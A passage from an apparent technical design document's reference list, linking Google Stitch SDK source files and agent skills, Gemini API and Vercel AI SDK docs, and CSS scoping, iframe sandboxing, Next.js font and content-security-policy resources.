  - API Base URL (`constants.ts`): https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/src/constants.ts
  - Authentication Headers (`auth.ts`): https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/src/auth.ts
  - Transport & Non-Retry Guard (`client.ts`): https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/src/client.ts
  - Error Classification (`error-mapping.ts`): https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/src/spec/error-mapping.ts
  - Private REST Upload Handler (`upload-handler.ts` & `spec/upload.ts`): https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/src/upload-handler.ts and https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/src/spec/upload.ts
  - Generated `Project.generate()` Signature (`project.ts`): https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/generated/src/project.ts
  - HTML/Tailwind Output Extraction (`extract-tailwind.ts` & `stitch-html.ts`): https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/examples/extract-tailwind.ts and https://github.com/google-labs-code/stitch-sdk/blob/main/packages/sdk/test/helpers/stitch-html.ts
- **Google Stitch Official Agent Skills & CLI Extension:**
  - Upload-to-Stitch Skill (V1 vs V2 Canvas): https://github.com/google-labs-code/stitch-skills/blob/main/plugins/stitch-design/skills/upload-to-stitch/SKILL.md
  - Generate-Design Skill: https://github.com/google-labs-code/stitch-skills/blob/main/plugins/stitch-design/skills/generate-design/SKILL.md
  - Design System Tool Schema: https://github.com/google-labs-code/stitch-skills/blob/main/plugins/stitch-design/skills/manage-design-system/reference/tool-schema.md
  - Stitch API Reference (`data-stitch-id` & Tailwind config): https://github.com/google-labs-code/stitch-skills/blob/main/plugins/stitch-build/skills/react-components/resources/stitch-api-reference.md
  - Gemini CLI Stitch Extension (Auth Setup): https://github.com/gemini-cli-extensions/stitch
  - Google Stitch Product Site: https://stitch.withgoogle.com/
- **Google Gemini API & Vercel AI SDK (Primary Fallback):**
  - Gemini API Pricing: https://ai.google.dev/gemini-api/docs/pricing
  - Gemini API Image Understanding: https://ai.google.dev/gemini-api/docs/image-understanding
  - Gemini API Structured Outputs: https://ai.google.dev/gemini-api/docs/structured-output
  - Gemini API Rate Limits: https://ai.google.dev/gemini-api/docs/rate-limits
  - Gemini API Additional Terms of Service: https://ai.google.dev/gemini-api/terms
  - Official Google GenAI JS SDK (`@google/genai`): https://github.com/googleapis/js-genai
  - Vercel AI SDK Google Generative AI Provider (`@ai-sdk/google`): https://ai-sdk.dev/providers/ai-sdk-providers/google-generative-ai
- **CSS Security, Scoping, Iframe Sandboxing, Next.js & Google Fonts:**
  - OWASP WSTG — Testing for CSS Injection: https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/05-Testing_for_CSS_Injection
  - MDN `<iframe>` (`sandbox` & `srcdoc`): https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe
  - W3C CSS Cascading and Inheritance Level 6 (`@scope`): https://www.w3.org/TR/css-cascade-6/
  - MDN `@scope` (Baseline 2026): https://developer.mozilla.org/en-US/docs/Web/CSS/@scope
  - CSS-Tree AST Parser: https://github.com/csstree/csstree
  - PostCSS: https://postcss.org/
  - Lightning CSS: https://lightningcss.dev/
  - Google Fonts CSS2 API: https://developers.google.com/fonts/docs/css2
  - Google Fonts Developer API (Catalog): https://developers.google.com/fonts/docs/developer_api
  - Next.js Font Optimization (`next/font/google` static scope rule): https://nextjs.org/docs/app/getting-started/fonts
  - Next.js Content Security Policy Guide: https://nextjs.org/docs/app/guides/content-security-policy
